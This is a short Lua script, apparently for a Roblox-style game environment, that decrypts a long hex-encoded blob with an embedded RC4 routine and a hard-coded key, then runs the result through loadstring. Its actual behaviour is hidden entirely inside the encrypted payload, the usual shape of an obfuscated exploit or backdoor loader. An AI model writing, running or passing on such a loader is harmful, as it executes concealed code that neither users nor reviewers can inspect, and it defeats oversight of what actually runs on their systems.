--[[ ⚓ El Capitan on top ]]
local k="2a81f4afa62967b91a1769cea91754bb7dbfc7fb136864821698fe1043ad22dc"
local d="3aa705d10c12ae425c7f8ce8f7bbc6677b4e113cdb5bdb7ffe0c10f3c49cd1930b0aad8403857cefcf433a53d945e8862aaa4b9d5f3592c2cb37f09897d3ca9ec21df3b235fcc28cf8694de6928c881ca668a89e65bb8101af04d324cd65e9a7d6a1d9eecfd114f1ad5f8f7c341d60471efb414c1e1a75d1d7dd435b58dc1757f20056cb3c143f102dff3b2686de45a59002dde57e41b89b482d6e27404ca5df5aec3867d29988da4c877fb60494f82bf4e8942aedbd5a58f086574b0b285f06bd82ade0a443e9fb16b92dbda2925e5832bf435eac3271c7975e3ea15fd729b27a8ee4bf061aefd4d3eac7c0c0c32e03f6c861c94403afddb2a61f352f5fdc01f79755cea7c4afb10fb5dd4163e6118238db2fab92fd9f6cc53b83c5eb762848c9bc8a6e2cb9c9939617d80c52e2a563725a616fcf9625d2bd58de6e704ac61998e42fe4650f5e1ee10c0d571ca14d3d37fee3e82659a65076368500bfcc9d527d0c6d7cf7ef11a23e8479d4e837dd340c4946095099a3cfba5e6e5dae42328ac7a4f632534d76c4e5f99b7165ae01391f94654d8ef21b782bc8a011d5e11d3e6debac3fe109ccdb42553408817cdb157b916761cfe7be06657939be347c43e690db4af276115d9b238fc4267d4086573aadfb1258f5931a5a0c7ec6ad0b5847"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
